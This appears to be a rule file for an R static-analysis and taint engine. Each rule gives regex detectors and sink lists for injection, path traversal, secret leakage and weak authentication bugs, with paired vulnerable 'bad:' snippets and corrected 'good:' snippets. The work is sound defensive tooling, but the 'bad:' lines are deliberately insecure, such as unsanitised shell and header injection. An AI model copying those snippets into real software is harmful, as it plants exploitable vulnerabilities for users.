# R rules. `sink:` lines feed the R taint engine (R/taint.R): sources are
# commandArgs(), Sys.getenv(), readline(), scan(), menu(), file.choose(),
# readLines(stdin) and the request objects input$, req$, request$,
# session$. A sink is pkg::name:ARGS where ARGS lists positions, argument
# names or * (every argument). Without `kind:` only the rule's own
# `sanitizer:` entries (and match.arg) clear its taint.
family: r
base: 4000

@ single-pass-dotdot-strip
r re \b(?:readLines|read\.csv|read\.table|readRDS|source|file|unlink|file\.remove|writeLines|saveRDS)\s*\(\s*(?:g?sub|stringr::str_remove(?:_all)?|str_remove(?:_all)?)\s*\(\s*(?:pattern\s*=\s*)?["'][^"']*\.\.
r re (?m)^\s*(\w+)\s*<-\s*(?:g?sub|str_remove(?:_all)?)\s*\(\s*["'][^"']*\.\.[^\n]*\n(?:[^\n]*\n){0,5}?[^\n]*\b(?:readLines|read\.csv|readRDS|source|file|unlink|writeLines)\s*\([^)]*\b\1\b

@ unnormalized-path-check
r rc \bif\s*\(\s*!?\s*(?:startsWith|endsWith|grepl)\s*\(\s*((?:input|req|request)\$[\w$]+)[^)]*\)\s*\)\s*(?:\{[^}]*)?\b(?:readLines|read\.csv|readRDS|source|file|writeLines|file\.copy|unlink)\s*\(\s*\1\b

@ tainted-glob
sink: base::unlink:1
sink: base::Sys.glob:1
sink: base::list.files:pattern
sink: base::dir:pattern
sink: fs::dir_ls:glob
bad: unlink(file.path(cache, input$f))
good: unlink(file.path(cache, match.arg(input$f, cached_files)), expand = FALSE)

@ tainted-shell-open
sink: base::shell.exec:1
sink: utils::browseURL:1
c,cpp rc \bShellExecute(?:Ex)?[AW]?\s*\([^;]*,\s*[a-z_]\w*\s*,
bad: shell.exec(file.path(dir, input$f))
good: shell.exec(file.path(dir, "report.html"))

@ tainted-url-attribute
r rc \b(?:tags\$(?:a|img|iframe|script|link|form|area)|shiny::a|a)\s*\([^)]*\b(?:href|src|action|on\w+)\s*=\s*(?:input|req|request)\$ !! grepl\s*\(\s*["']\^https
bad: tags$a(href = input$link, 'open')
good: tags$a(href = if (grepl("^https://", input$link)) input$link else "#", 'open')

@ xml-injection
sink: xml2::read_xml:1
sink: xml2::read_html:1
sink: XML::xmlParse:1
sink: XML::xmlTreeParse:1
sink: XML::htmlParse:1
bad: read_xml(paste0('<q>', input$term, '</q>'))
good: doc <- xml_new_root("q"); xml_text(doc) <- input$term

@ crlf-injection
sink: httr::add_headers:*
sink: curl::handle_setheaders:*
sink: sendmailR::sendmail:subject,headers
r rc \bres\$(?:setHeader|setCookie)\s*\([^)]*(?:input|req|request)\$ !! gsub\s*\(\s*["']\[\\\\r\\\\n\]
sanitizer: base::encodeString
bad: res$setHeader('X-User', req$args$name)
good: res$setHeader('X-User', gsub('[\\r\\n]', '', req$args$name))

@ code-file-injection
r rc \b(?:writeLines|cat|write)\s*\([^\n]*(?:input|req|request)\$[^\n]*\bfile\s*=\s*["']
r re \b(?:writeLines|cat|write)\s*\([^\n]*(?:input|req|request)\$[^\n]*["'][^"']*\.(?:R|r|Rprofile|Renviron|Rmd)["']
bad: cat(sprintf("key <- '%s'\n", input$v), file = 'settings.R')
good: saveRDS(list(key = input$v), file = 'settings.rds')

@ xml-unvalidated-parse precision=low
sink: xml2::read_xml:1
sink: XML::xmlParse:1
python rc \b(?:lxml\.)?etree\.fromstring\s*\( !! XMLSchema
java rc \.newDocumentBuilder\s*\(\s*\)\s*\.parse\s*\( !! setSchema
bad: doc <- read_xml(req$body)
good: doc <- read_xml("config.xml")

@ ambiguous-input-parse precision=low
r rc \bif\s*\(\s*(?:as\.logical|as\.numeric|type\.convert)\s*\(\s*(?:input|req|request)\$
python rc \byaml\.load\s*\([^)]*request\.
bad: if (as.logical(req$args$admin)) grant()
good: if (identical(req$args$admin, "true")) grant()

@ log-injection
r rc \b(?:logger::)?log_(?:info|warn|error|debug|trace|success|fatal)\s*\([^)]*(?:input|req|request|session)\$ !! encodeString|gsub\s*\(
r re \b(?:logger::)?log_(?:info|warn|error|debug|trace)\s*\(\s*["'][^"']*\{(?:input|req|request|session)\$
r rc \b(?:futile\.logger::)?flog\.\w+\s*\([^)]*(?:input|req|request|session)\$ !! encodeString
python rc \blogging\.\w+\s*\([^)]*\brequest\.(?:args|form|values|json|headers)
javascript,typescript rc \b(?:logger|console)\.(?:info|log|warn|error)\s*\([^)]*\breq\.(?:query|body|params|headers)
bad: logger::log_info('login {req$args$user}')
good: logger::log_info('login {encodeString(req$args$user)}')

@ hand-built-csv
r rc \b(?:cat|writeLines)\s*\(\s*paste0?\s*\([^)]*(?:input|req|request)\$[^)]*sep\s*=\s*["']
r re \b(?:cat|writeLines)\s*\(\s*paste0?\s*\((?=[^)]*(?:input|req|request)\$)[^)]*sep\s*=\s*["'][,;\t|]["']
python re \.write\s*\(\s*["'],["']\.join\s*\([^)]*request\.
bad: cat(paste(input$a, input$b, sep = ","), file = f, append = TRUE)
good: write.table(data.frame(a = input$a, b = input$b), f, sep = ",", append = TRUE, col.names = FALSE)

@ header-crlf-injection
sink: httr::add_headers:*
r rc \bres\$setHeader\s*\([^,]*,\s*(?:input|req|request)\$ !! gsub\s*\(
r rc \bres\$headers\[\[[^\]]*\]\]\s*<-\s*(?:input|req|request)\$
bad: res$setHeader("Location", req$args$next_url)
good: res$setHeader("Location", gsub("[\r\n]", "", req$args$next_url))

@ mail-header-injection
sink: sendmailR::sendmail:subject,from,to,headers
sink: emayili::subject:2
sink: emayili::to:2
python rc \bmsg\[\s*["'](?:Subject|To|From|Cc)["']\s*\]\s*=\s*request\.
php rc \bmail\s*\([^;]*\$_(?:GET|POST|REQUEST)
bad: sendmail(from, to, subject = input$subject, msg = body)
good: sendmail(from, to, subject = gsub("[\r\n]", "", input$subject), msg = body)
sanitizer: base::gsub

@ protocol-terminator-injection precision=low
r rc \bwriteLines\s*\(\s*c\s*\([^)]*(?:input|req|request)\$[^)]*\)\s*,\s*\w*sock
python rc \b\w*sock\w*\.send(?:all)?\s*\([^)]*request\.
bad: writeLines(c("DATA", input$body, "."), sock)
good: writeLines(c("DATA", gsub("(?m)^\\.", "..", input$body, perl = TRUE), "."), sock)

@ argv-option-injection
r re \b(?:processx::run|run|system2|sys::exec_wait|sys::exec_internal)\s*\([^,]+,\s*(?:args\s*=\s*)?c\s*\((?:(?!["']--["'])[^()])*?(?:input|req|request)\$
python rc \bsubprocess\.(?:run|call|Popen|check_output)\s*\(\s*\[[^\]]*\brequest\.(?:args|form|values|json) !! ["']--["']
javascript,typescript rc \b(?:execFile|spawn)\s*\(\s*["'][^"']*["']\s*,\s*\[[^\]]*\breq\.(?:query|body|params) !! ["']--["']
bad: processx::run("git", c("clone", input$url))
good: processx::run("git", c("clone", "--", input$url))

@ control-sequence-injection precision=low
r rc \bcat\s*\(\s*readLines\s*\(\s*url\s*\( !! ansi_strip|gsub\s*\(
r rc \b(?:cat|message|cli::cli_text)\s*\([^)]*(?:input|req|request)\$ !! ansi_strip|gsub\s*\(
bad: cat(readLines(url(input$u)), sep = "\n")
good: cat(cli::ansi_strip(readLines(url(input$u))), sep = "\n")

@ latex-injection
r rc \bescape\s*=\s*FALSE\b && \bformat\s*=\s*["']
r re \b(?:kable|kbl|kableExtra::kbl|knitr::kable|xtable::print\.xtable|print)\s*\([^)]*format\s*=\s*["']latex["'][^)]*escape\s*=\s*FALSE
bad: kableExtra::kbl(df_from_upload, format = "latex", escape = FALSE)
good: kableExtra::kbl(df_from_upload, format = "latex")

@ glue-template-injection
sink: glue::glue_sql:1
sink: glue::glue:1
sink: glue::glue_data:2
sink: stringr::str_glue:1
bad: glue::glue(input$template)
good: glue::glue("Hello {name}", name = input$name)

@ dynamic-name-lookup
sink: base::get:1
sink: base::mget:1
sink: base::exists:1
sink: base::match.fun:1
sink: base::do.call:1
bad: do.call(input$fn, list(x))
good: do.call(match.arg(input$fn, c("mean", "median")), list(x))

@ glob-injection
sink: base::Sys.glob:1
sink: base::list.files:pattern
r rc \bunlink\s*\([^\n]*(?:input|req|request)\$[^\n]*\brecursive\s*=\s*TRUE !! expand\s*=\s*FALSE
r re \bpaste0?\s*\([^)]*["'][^"']*\bLIKE\s*['"]?%?["']\s*,\s*(?:input|req|request)\$
bad: unlink(file.path(cache, input$name), recursive = TRUE)
good: unlink(file.path(cache, basename(input$name)), recursive = TRUE, expand = FALSE)

@ hand-built-json
r re \bpaste0?\s*\(\s*(?:'\s*[\[{<][^']*'|"\s*[\[{<][^"]*")\s*,\s*(?:input|req|request)\$
r re \bsprintf\s*\(\s*["']\s*[\[{<][^"']*%s[^"']*["']\s*,\s*(?:input|req|request)\$
python re \bf["']\s*\{\s*["'][^"']*["']\s*:\s*["']\{request\.
javascript,typescript re ['"`]\s*\{\s*"[^"]*"\s*:\s*"['"`]\s*\+\s*req\.(?:query|body|params)
bad: body <- paste0('{"q":"', input$q, '"}')
good: body <- jsonlite::toJSON(list(q = input$q), auto_unbox = TRUE)

@ single-strip-leading
r re \bsub\s*\(\s*["']\^(?:/|\\\\\.\\\\\./|\\\\\.)["']\s*,\s*["']["']\s*,\s*(?:input|req|request)\$
python re \.replace\s*\(\s*["']\.\./["']\s*,\s*["']["']\s*,\s*1\s*\)
javascript,typescript re \.replace\s*\(\s*["']/["']\s*,\s*["']["']\s*\)
bad: f <- sub("^/", "", input$f)
good: f <- sub("^/+", "", input$f)

@ trailing-char-extension-check precision=low
r rc \bif\s*\(\s*!?\s*(?:endsWith|grepl)\s*\(\s*(\w+)\s*,[^)]*\)\s*\)[^\n]*\b(?:file\.copy|writeLines|saveRDS|file\.rename)\s*\([^)]*\b\1\b !! trimws\s*\(|normalizePath
python rc \bif\s+not\s+(\w+)\.endswith\s*\([^)]*\)\s*:[^\n]*\n?[^\n]*\b(?:open|shutil\.copy|save)\s*\([^)]*\b\1\b
bad: if (!endsWith(f, ".exe")) file.copy(tmp, file.path(dir, f))
good: f <- trimws(f); if (!endsWith(tolower(f), ".exe")) file.copy(tmp, file.path(dir, f))

@ single-strip-trailing precision=low
r re \bsub\s*\(\s*["'](?:/|\\\\\.)\$["']\s*,\s*["']["']\s*,\s*(?:input|req|request)\$
javascript,typescript re \.replace\s*\(\s*/\\/\$/\s*,
bad: d <- sub("/$", "", input$dir)
good: d <- sub("/+$", "", input$dir)

@ single-pass-strip
r re \b(?:gsub|stringr::str_remove_all|str_remove_all|str_replace_all)\s*\(\s*["'](?:\.\./|\.\.|<script>|<script|javascript:|%2e%2e)["']\s*,\s*(?:["']["']\s*,\s*)?(?:input|req|request)\$
python re \.replace\s*\(\s*["'](?:\.\./|\.\.|<script>)["']\s*,\s*["']["']\s*\)
javascript,typescript re \.replace(?:All)?\s*\(\s*["'](?:\.\./|\.\.|<script>)["']\s*,\s*["']["']\s*\)
php re \bstr_replace\s*\(\s*["'](?:\.\./|\.\.|<script>)["']\s*,\s*["']["']
java re \.replace\s*\(\s*"(?:\.\./|\.\.|<script>)"\s*,\s*""\s*\)
bad: x <- gsub("<script>", "", input$x, fixed = TRUE)
good: x <- htmltools::htmlEscape(input$x)

@ split-without-limit
r rc \bstrsplit\s*\([^)]*\)\s*\[\[\s*1\s*\]\]\s*\[\s*2\s*\]
python rc \.split\s*\(\s*["'][^"']*["']\s*\)\s*\[\s*1\s*\]
javascript,typescript rc \.split\s*\(\s*["'][^"']*["']\s*\)\s*\[\s*1\s*\]
bad: val <- strsplit(line, "=", fixed = TRUE)[[1]][2]
good: val <- sub("^[^=]*=", "", line)

@ hand-parsed-url precision=low
r re \bstrsplit\s*\(\s*sub\s*\(\s*["']\^https\?://
r re \bsub\s*\(\s*["']\^https\?://["'][^)]*\)[^\n]*\bstrsplit\b
python re \.split\s*\(\s*["']://["']\s*\)
javascript,typescript re \.split\s*\(\s*["']://["']\s*\)
bad: host <- strsplit(sub("^https?://", "", u), "/")[[1]][1]
good: host <- curl::curl_parse_url(u)$host

@ decode-after-validate
r re \bif\s*\(\s*!?\s*grepl\s*\([^)]*\)\s*\)[^\n]*\b(?:URLdecode|curl::curl_unescape|curl_unescape)\s*\(
python rc \bif\b[^\n]*:\s*\n?[^\n]*\b(?:urllib\.parse\.)?unquote\s*\(
javascript,typescript rc \bif\s*\([^)]*\)[^\n]*\bdecodeURIComponent\s*\(
bad: if (!grepl("\\.\\.", p)) readLines(file.path(d, URLdecode(p)))
good: p <- URLdecode(p); if (!grepl("\\.\\.", p)) readLines(file.path(d, p))

@ double-decode
r rc \b(URLdecode|utils::URLdecode|curl::curl_unescape|curl_unescape|xml2::url_unescape|jsonlite::base64_dec|openssl::base64_decode|base64enc::base64decode)\s*\(\s*\1\s*\(
python rc \b(unquote|unquote_plus|b64decode)\s*\(\s*(?:[\w.]+\.)?\1\s*\(
javascript,typescript rc \b(decodeURIComponent|decodeURI|unescape|atob)\s*\(\s*\1\s*\(
bad: p <- URLdecode(URLdecode(req$args$path))
good: p <- URLdecode(req$args$path)

@ mixed-decoding precision=low
r re \biconv\s*\(\s*(\w+)\s*,\s*["']([^"']+)["'][^\n]*\n?[^\n]*\biconv\s*\(\s*\1\s*,\s*["'](?!\2["'])[^"']+["']
python re \b(\w+)\.decode\s*\(\s*["']([^"']+)["']\s*\)[^\n]*\n?[^\n]*\b\1\.decode\s*\(\s*["'](?!\2["'])
bad: a <- iconv(x, "latin1", "UTF-8"); b <- iconv(x, "UTF-8", "ASCII")
good: a <- iconv(x, "latin1", "UTF-8"); b <- iconv(a, "UTF-8", "ASCII")

@ normalize-after-validate
r rc \bstopifnot\s*\([^\n;]*?\b(\w+)\s*\)+\s*;?\s*\n?\s*\1\s*<-\s*(?:stringi::)?stri_trans_(?:nfc|nfkc|nfd|nfkd|general)\s*\(\s*\1\b
python rc \bif\b[^\n]*\b(\w+)\b[^\n]*\n[^\n]*\b\1\s*=\s*unicodedata\.normalize\s*\([^)]*\b\1\b
javascript,typescript rc \bif\s*\([^)]*\b(\w+)\b[^)]*\)[^\n]*\n?[^\n]*\b\1\s*=\s*\1\.normalize\s*\(
bad: stopifnot(!grepl("/", u)); u <- stringi::stri_trans_nfkc(u)
good: u <- stringi::stri_trans_nfkc(u); stopifnot(!grepl("/", u))

@ case-sensitive-denylist
r rc \bif\s*\(\s*tools::file_ext\s*\(\s*\w+\s*\)\s*%in%
python rc \bif\s+os\.path\.splitext\s*\(\s*\w+\s*\)\s*\[\s*1\s*\]\s+in\b
javascript,typescript rc \bpath\.extname\s*\(\s*\w+\s*\)\s*===?
bad: if (tools::file_ext(f) %in% c("exe", "sh")) stop("blocked")
good: if (tolower(tools::file_ext(f)) %in% c("exe", "sh")) stop("blocked")

@ transform-after-validate
r rc \bstopifnot\s*\([^\n;]*?\b(\w+)\s*\)+\s*;?\s*\n?\s*\1\s*<-\s*(?:URLdecode|utils::URLdecode|curl::curl_unescape|tolower|toupper|normalizePath|gsub|sub)\s*\(
python rc \bassert\b[^\n]*\b(\w+)\b[^\n]*\n\s*\1\s*=\s*(?:unquote|\1\.(?:lower|replace))\b
bad: stopifnot(grepl("^[a-z]+$", x)); x <- URLdecode(x); system2("tool", x)
good: x <- URLdecode(x); stopifnot(grepl("^[a-z]+$", x)); system2("tool", x)

@ path-validate-before-decode
r rc \b(?:URLdecode|utils::URLdecode|curl::curl_unescape|curl_unescape|iconv|enc2native|chartr)\s*\(\s*(?:basename|normalizePath|fs::path_sanitize|path_sanitize)\s*\(
bad: f <- URLdecode(basename(req$args$f)); readLines(file.path(dir, f))
good: f <- basename(URLdecode(req$args$f)); readLines(file.path(dir, f))

@ url-decode-handling
r rc \b(?:URLdecode|utils::URLdecode|curl::curl_unescape)\s*\(\s*(?:basename|normalizePath)\s*\(
python rc \bunquote\s*\(\s*os\.path\.basename\s*\(
javascript,typescript rc \bdecodeURIComponent\s*\(\s*path\.basename\s*\(
bad: f <- URLdecode(basename(req$args$f))
good: f <- basename(URLdecode(req$args$f))

@ strip-dotdot
r re \b(?:g?sub|stringr::str_remove(?:_all)?|str_remove(?:_all)?|stringr::str_replace_all|str_replace_all)\s*\(\s*(?:pattern\s*=\s*)?["'](?:\.\./|\.\.\\\\\\\\|\\\\\.\\\\\./|\.\.|\\\\\.\\\\\.)["']\s*,\s*["']["']
bad: f <- gsub("../", "", input$f, fixed = TRUE)
good: f <- basename(input$f)

@ wildcard-allowlist
r re \bsetHeader\s*\(\s*["']Access-Control-Allow-Origin["']\s*,\s*["']\*["']
r re \bpr_set_cors\s*\([^)]*\borigin\s*=\s*["']\*["']
python re \bALLOWED_HOSTS\s*=\s*\[\s*["']\*["']
python re \bCORS\s*\([^)]*\borigins\s*=\s*["']\*["']
javascript,typescript re \borigin\s*:\s*["']\*["'][^}]*\bcredentials\s*:\s*true
nginx,apache re \bAccess-Control-Allow-Origin["']?\s+["']?\*
bad: res$setHeader("Access-Control-Allow-Origin", "*")
good: res$setHeader("Access-Control-Allow-Origin", "https://app.example.org")

@ denylist-filter
r re \b(?:system|system2|shell|pipe|HTML|dbGetQuery|dbExecute|readLines)\s*\([^\n]*\bgsub\s*\(\s*["']\[[^\]"']*[;&|`$<>][^\]"']*\]["']\s*,\s*["']["']
python re \b(?:os\.system|subprocess\.\w+)\s*\([^\n]*\bre\.sub\s*\(\s*r?["']\[[^\]"']*[;&|`$][^\]"']*\]["']
bad: system(paste("ping", gsub("[;&|]", "", input$host)))
good: system2("ping", shQuote(input$host))

@ unanchored-validation-regex
r re \bif\s*\(\s*!\s*grepl\s*\(\s*["'](?!\^)[^"']*["']\s*,[^)]*\)\s*\)\s*(?:stop|return)\b
r re \bstopifnot\s*\(\s*grepl\s*\(\s*["'](?!\^)[^"']*["']\s*,
r re \bif\s*\(\s*!\s*grepl\s*\(\s*["']\^[^"']*[^$"']["']\s*,[^)]*\)\s*\)\s*(?:stop|return)\b
bad: if (!grepl("[a-z0-9]+", id)) stop("bad id")
good: if (!grepl("^[a-z0-9]+$", id)) stop("bad id")

@ narrow-validation-regex precision=low
r re \bgrepl\s*\(\s*["']\^\[A-Za-z\]\+\$["']
r re \bgrepl\s*\(\s*["'][^"']*\\\\\.\[A-Za-z\]\{2,[34]\}
python re \bre\.(?:match|fullmatch)\s*\(\s*r?["']\^?\[A-Za-z\]\+\$?["']
javascript,typescript re /\^\[A-Za-z\]\+\$/
bad: if (!grepl("^[A-Za-z]+$", name)) stop("invalid name")
good: if (!grepl("^[\\p{L}' -]+$", name, perl = TRUE)) stop("invalid name")

@ readbin-no-endian
r re \b(?:readBin|writeBin)\s*\([^)]*["'](?:integer|int|numeric|double|complex)["'](?![^)]*\bendian\s*=)[^)]*\)
bad: hdr <- readBin(con, "integer", n = 4, size = 4)
good: hdr <- readBin(con, "integer", n = 4, size = 4, endian = "little")

@ secret-in-response
r re \bpaste0?\s*\([^)]*["'][^"']*[?&](?i:api_?key|key|token|secret|password)=["']\s*,
python re \bf["'][^"']*[?&](?i:api_?key|key|token|secret|password)=\{
javascript,typescript re [`][^`]*[?&](?i:api_?key|key|token|secret|password)=\$\{
bad: httr::GET(paste0(base, "?api_key=", Sys.getenv("API_KEY")))
good: httr::GET(base, httr::add_headers(Authorization = paste("Bearer", Sys.getenv("API_KEY"))))

@ small-cell-disclosure precision=low
r rc \bwrite\.csv\s*\(\s*(?:dplyr::)?count\s*\( !! \bfilter\s*\([^)]*\bn\s*>=?
r rc \bwrite\.csv\s*\(\s*table\s*\(
python rc \.groupby\s*\([^)]*\)\s*\.size\s*\(\s*\)\s*\.to_csv\s*\(
bad: write.csv(count(df, area, offence), "public.csv")
good: write.csv(dplyr::filter(count(df, area, offence), n >= 10), "public.csv")

@ login-user-enumeration
r,python,javascript,typescript,java,php,go re (?is)["'](?:user not found|no such user|unknown (?:user|email|account)|user does not exist)["'].{0,400}?["'](?:wrong|incorrect|invalid) password["']
bad: if (is.null(u)) return(list(error = "user not found")); if (!ok) return(list(error = "wrong password"))
good: if (is.null(u) || !ok) return(list(error = "invalid credentials"))

@ auth-early-return precision=low
r rc \bif\s*\(\s*is\.null\s*\(\s*\w+\s*\)\s*\)\s*return\s*\(\s*FALSE\s*\)\s*;?\s*\n?\s*(?:sodium::)?password_verify\s*\(
python rc \bif\s+\w+\s+is\s+None\s*:\s*\n?\s*return\s+False\s*\n\s*return\s+(?:bcrypt\.checkpw|check_password_hash)\s*\(
bad: if (is.null(u)) return(FALSE); sodium::password_verify(u$hash, pw)
good: h <- if (is.null(u)) dummy_hash else u$hash; ok <- sodium::password_verify(h, pw); !is.null(u) && ok

@ secret-in-output
r rc \b(?:stop|warning|message|cat|print|simpleError)\s*\([^)]*(?:\b\w*(?i:password|passwd|secret|token|api_?key|private_?key|credential)\w*\b|Sys\.getenv\s*\(\s*"\s*"\s*\))
r re \b(?:stop|warning|message|cat|print|simpleError)\s*\([^)]*Sys\.getenv\s*\(\s*["']\w*(?i:pass|secret|token|key|credential)\w*["']
bad: stop("auth failed with key ", Sys.getenv("API_KEY"))
good: stop("auth failed; check the API_KEY environment variable")

@ unsanitized-errors-to-client also=CWE-550
r rc \boptions\s*\(\s*shiny\.sanitize\.errors\s*=\s*FALSE
r rc \boptions\s*\(\s*(?:shiny\.fullstacktrace|plumber\.debug)\s*=\s*TRUE
r rc \b(?:pr_set_debug\s*\([^)]*TRUE|\$setDebug\s*\(\s*TRUE)
bad: options(shiny.sanitize.errors = FALSE)
good: options(shiny.sanitize.errors = TRUE)

@ workspace-dump
r rc \bsave\.image\s*\(
r rc \bsave\s*\(\s*list\s*=\s*ls\s*\(
r rc \bsaveRDS\s*\(\s*environment\s*\(\s*\)
python rc \bpickle\.dump\s*\(\s*(?:locals|globals)\s*\(\s*\)
repo path (?:^|/)(?:\.RData|\.Rhistory|\.env|id_rsa|id_ed25519|credentials\.json)$|\.pem$
bad: save.image("session.RData")
good: saveRDS(model, "model.rds")

@ write-under-www
r re \b(?:writeLines|write\.csv|write\.table|saveRDS|save|writeBin|cat|file\.copy|download\.file)\s*\([^)]*["'](?:inst/)?www/
bad: saveRDS(user_data, "www/cache.rds")
good: saveRDS(user_data, file.path(tools::R_user_dir("app", "cache"), "cache.rds"))

@ truncated-log-field precision=low
r rc \b(?:log_\w+|flog\.\w+|message)\s*\([^)]*\b(?:substr|strtrim|substring)\s*\(\s*(?:input|req|request)\$
python rc \blogging\.\w+\s*\([^)]*\brequest\.\w+(?:\.\w+)*\s*\[\s*:\s*\d+\s*\]
bad: log_info("bad request: ", substr(req$postBody, 1, 20))
good: log_info("bad request: ", encodeString(req$postBody))

@ auth-failure-unlogged precision=low
r rc \b\w*(?i:login|auth|verify|permission|check_token)\w*\s*<-\s*function\s*\([^)]*\)\s*\{[^}]*\breturn\s*\(\s*FALSE\s*\) !! \b(?:log_\w+|flog\.\w+|message|warning)\s*\(
python rc (?s)\bdef\s+\w*(?i:login|auth|verify|check_token)\w*\s*\([^)]*\)\s*:(?:(?!\ndef ).)*?\breturn\s+False !! \blog(?:ging|ger)?\.\w+\s*\(
bad: verify_token <- function(t) { if (!valid(t)) return(FALSE); TRUE }
good: verify_token <- function(t) { if (!valid(t)) { log_warn("invalid token"); return(FALSE) }; TRUE }

@ log-noncanonical-name precision=low
r rc \blog_\w+\s*\([^)]*((?:input|req|request)\$[\w$]+)[^)]*\)\s*;?\s*\n?[^\n]*\bnormalizePath\s*\([^)]*\1
bad: log_info("read ", input$f); readLines(normalizePath(file.path(d, input$f)))
good: p <- normalizePath(file.path(d, input$f)); log_info("read ", p); readLines(p)

@ unguarded-request-field precision=low
r rc \brender\w+\s*\([^)]*\[\[\s*input\$\w+\s*\]\] !! \breq\s*\(|validate\s*\(|is\.null\s*\(
python rc \brequest\.(?:args|json|form)\s*\[\s*["'] !! \.get\s*\(
javascript,typescript rc \breq\.(?:query|body)\.\w+\.\w+ !! \bif\s*\(\s*!?\s*req\.
bad: output$p <- renderPlot(hist(data[[input$col]]))
good: output$p <- renderPlot({ req(input$col); hist(data[[input$col]]) })

@ switch-no-default
r rc \bswitch\s*\(\s*(?:input|req|request)\$[\w$]+\s*,(?:\s*\w+\s*=\s*[^,()]+(?:\([^()]*\))?\s*,?)+\s*\)
python rc \b\w+\s*\[\s*request\.(?:args|form)\s*\[
bad: f <- switch(input$method, mean = mean, median = median)
good: f <- switch(input$method, mean = mean, median = median, stop("unknown method"))

@ query-string-concat
r re \bpaste0?\s*\([^)]*["'][^"']*\?[^"']*=["']\s*,\s*(?:input|req|request)\$ !! URLencode|curl_escape|utils::URLencode
python re \bf["'][^"']*\?[^"']*=\{request\.
javascript,typescript re [`][^`]*\?[^`]*=\$\{req\.(?:query|body|params) !! encodeURIComponent
php re ["'][^"']*\?[^"']*=["']\s*\.\s*\$_(?:GET|POST|REQUEST)
bad: httr::GET(paste0(api, "?user=", input$user))
good: httr::GET(api, query = list(user = input$user))

@ mass-assignment-args
r rc \bdo\.call\s*\(\s*[\w.:]+\s*,\s*(?:req\$(?:args|body)|input)\s*\)
r rc \bmodifyList\s*\(\s*\w+\s*,\s*req\$(?:args|body)\s*\)
python rc \b\w+\s*\(\s*\*\*\s*request\.(?:args|json|form|values)
javascript,typescript rc \bObject\.assign\s*\(\s*\w+\s*,\s*req\.body\s*\)
javascript,typescript rc \{\s*\.\.\.\s*req\.body\s*\}
php rc \b(?:create|fill|update)\s*\(\s*\$request->all\s*\(\s*\)\s*\)
bad: do.call(fit_model, req$args)
good: do.call(fit_model, req$args[c("formula", "data")])

@ unchecked-type-coercion precision=low
r rc (?s)\b(\w+)\s*<-\s*as\.(?:integer|numeric)\s*\(\s*(?:Sys\.getenv|readline|commandArgs|(?:input|req|request)\$)[^\n]*\n?[^\n]*\b(?:seq_len|rep|numeric|vector)\s*\(\s*\1\b !! is\.na\s*\(
python rc (?s)\b(\w+)\s*=\s*int\s*\(\s*(?:os\.environ|request\.)[^\n]*\n[^\n]*\brange\s*\(\s*\1\b
bad: n <- as.integer(Sys.getenv("N")); x <- seq_len(n)
good: n <- as.integer(Sys.getenv("N")); if (is.na(n) || n < 0) stop("N must be a count"); x <- seq_len(n)

@ cleartext-secret-storage also=CWE-522,CWE-538
r rc \b(?:writeLines|cat|write|write\.csv|saveRDS|save|yaml::write_yaml|jsonlite::write_json)\s*\(\s*\w*(?i:password|passwd|secret|token|api_?key|private_?key)\w*\b
r rc \bcat\s*\([^)]*\b\w*(?i:password|passwd|secret|token|api_?key)\w*\b[^)]*\bfile\s*=
bad: writeLines(password, "~/.myapp")
good: keyring::key_set_with_value("myapp", password = password)

@ recoverable-password-storage precision=low
r rc \b(?:openssl::)?aes_\w+_encrypt\s*\(\s*\w*(?i:pw|password|passwd)\w*\b
python rc \bFernet\s*\([^)]*\)\s*\.encrypt\s*\(\s*\w*(?i:pw|password)\w*
php rc \bopenssl_encrypt\s*\(\s*\$\w*(?i:pw|password)\w*
javascript,typescript rc \bcreateCipheriv\b[^;]*;[^;]*\.update\s*\(\s*\w*(?i:pw|password)\w*
bad: db$execute("INSERT ...", aes_cbc_encrypt(pw, key))
good: db$execute("INSERT ...", sodium::password_store(pw))

@ empty-password
r re \b(?:password|pwd|passwd|pass)\s*=\s*(?:""|'')
python re \b(?:password|passwd|pwd)\s*=\s*(?:""|'')
bad: dbConnect(RPostgres::Postgres(), user = "app", password = "")
good: dbConnect(RPostgres::Postgres(), user = "app", password = Sys.getenv("PGPASSWORD"))

@ secret-in-config-file lang=yaml file=inst/config.yml
yaml,ini,json,toml,properties re (?im)^\s*["']?\w*(?:password|passwd|secret|token|api_?key)\w*["']?\s*[:=]\s*["']?(?!\$\{|<|changeme|xxx|example|your|placeholder|""|''|\s*$)[^\s"'#]{8,}
bad: password: s3cr3tPassw0rd
good: password: ${DB_PASSWORD}

@ password-weak-encoding
r rc \b(?:base64enc::base64encode|openssl::base64_encode|jsonlite::base64_enc|base64_encode|base64encode|chartr|rev)\s*\(\s*\w*(?i:password|passwd|secret|token)\w*\b
python rc \bbase64\.b64encode\s*\(\s*\w*(?i:password|passwd|secret)\w*
bad: cfg$pw <- openssl::base64_encode(password)
good: cfg$pw <- sodium::password_store(password)

@ preserved-archive-permissions lang=python
python rc \.extractall\s*\((?![^)]*filter\s*=)[^)]*\) && \btarfile\b
bash,dockerfile rc \btar\s+(?:-\w*x\w*p|-\w*p\w*x|[^\n]*--(?:same-permissions|preserve-permissions))
good: tarfile.open(f).extractall(d, filter="data")

@ permissions-not-preserved precision=low lang=python
python re \bshutil\.copyfile\s*\(\s*["'][^"']*(?:id_rsa|id_ed25519|\.pem|\.key|credential)
r re \bfile\.copy\s*\([^)]*(?:key|secret|credential|\.pem)[^)]*copy\.mode\s*=\s*FALSE
bad: shutil.copyfile("id_ed25519", backup)
good: shutil.copy2("id_ed25519", backup); os.chmod(backup, 0o600)

@ missing-authorization precision=low lang=python
python re @\w+\.(?:get|route)\s*\(\s*["'][^"']*<\w+>[^\n]*\n\s*def\s+\w+\s*\([^)]*\)\s*:\s*\n\s+return\s+\w+\.get\s*\(\s*\w+\s*\) !! current_user|login_required|g\.user|session\[
java rc @PermitAll\b
bad: @app.get("/doc/<id>")¶def d(id):¶    return Doc.get(id)
good: @app.get("/doc/<id>")¶@login_required¶def d(id):¶    return Doc.get(id, owner=current_user.id)

@ auth-bypass-alternate-route precision=low lang=javascript
javascript,typescript rc (?s)\bapp\.(?:get|post|put|delete)\s*\([^;]*;.{0,300}?\bapp\.use\s*\(\s*auth\w*\s*\)
bad: app.get("/api/v1/x", h); app.use(auth); app.get("/api/v2/x", h)
good: app.use(auth); app.get("/api/v1/x", h)

@ ip-based-auth also=CWE-654
r rc \b(?:if|switch)\s*\([^)]*(?:req|request|session\$request)\$(?:REMOTE_ADDR|HTTP_X_FORWARDED_FOR)\s*(?:%in%|==)
